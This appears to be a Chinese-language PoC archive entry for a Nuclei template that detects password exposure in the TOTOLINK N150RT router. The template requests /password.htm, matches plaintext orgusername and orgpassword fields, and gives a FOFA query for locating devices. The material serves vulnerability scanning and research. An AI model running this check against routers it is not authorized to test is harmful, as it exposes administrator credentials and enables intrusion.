---
title: 'totolink-n150rt-password-exposure: TOTOLINK N150RT - Password Exposure'
cve: ''
severity: 高危
type: ''
vendor: totolink
product: TOTOLINK N150RT
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/totolink-n150rt-password-exposure.yaml
biupoc_url: https://poc.biu.life/ti/VLNTGBcCv6ddozP_Yx-fK8JnKg2_N745zyFUNwAFxWJKyfKjPHvZq6nbf78NVeMpNtpbkr8ZdAHIorlzE8zQS03LsEQqnCw0GtMW72jdxdRXxdI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/totolink-n150rt-password-exposure.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/totolink_n150rt_password_exposure/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/totolink-n150rt-password-exposure.yaml
- https://cve.imfht.com/poc_detail/7603c084afc4762f6945de8db7197d2b11b48791
---

# totolink-n150rt-password-exposure: TOTOLINK N150RT - Password Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VLNTGBcCv6ddozP_Yx-fK8JnKg2_N745zyFUNwAFxWJKyfKjPHvZq6nbf78NVeMpNtpbkr8ZdAHIorlzE8zQS03LsEQqnCw0GtMW72jdxdRXxdI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：TOTOLINK N150RT
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detects password exposure vulnerability in TOTOLINK N150RT router where sensitive credentials are exposed in the password.htm page.

## PoC

```yaml
id: totolink-n150rt-password-exposure

info:
  name: TOTOLINK N150RT - Password Exposure
  author: ritikchaddha
  severity: high
  description: |
    Detects password exposure vulnerability in TOTOLINK N150RT router where sensitive credentials are exposed in the password.htm page.
  reference:
    - https://github.com/fizz-is-on-the-way/Iot_vuls/blob/main/N150RT/Information_disclosure_password/imgs/2.png
  metadata:
    verified: true
    max-requests: 1
    vendor: totolink
    fofa-query: title="totolink"
  tags: totolink,router,exposure,credentials,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/password.htm"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "orgpassword="
          - "orgusername="
        condition: and

      - type: word
        part: body
        words:
          - "orgpassword=''"
        negative: true

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100e81f8e03ba9cb11c0e5926c48289a7c16c3cb73054de8349f8357b371987f42f02203ebaf20163659be4dab25f32fb5bd2c77f310e541353942dd99ea162b69c2a54:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_totolink-n150rt-password-exposure-totolink-n150rt-password-exposure.yaml`](../../pocs/2025/2025_totolink-n150rt-password-exposure-totolink-n150rt-password-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/totolink-n150rt-password-exposure.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/totolink_n150rt_password_exposure/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/totolink-n150rt-password-exposure.yaml
- https://cve.imfht.com/poc_detail/7603c084afc4762f6945de8db7197d2b11b48791
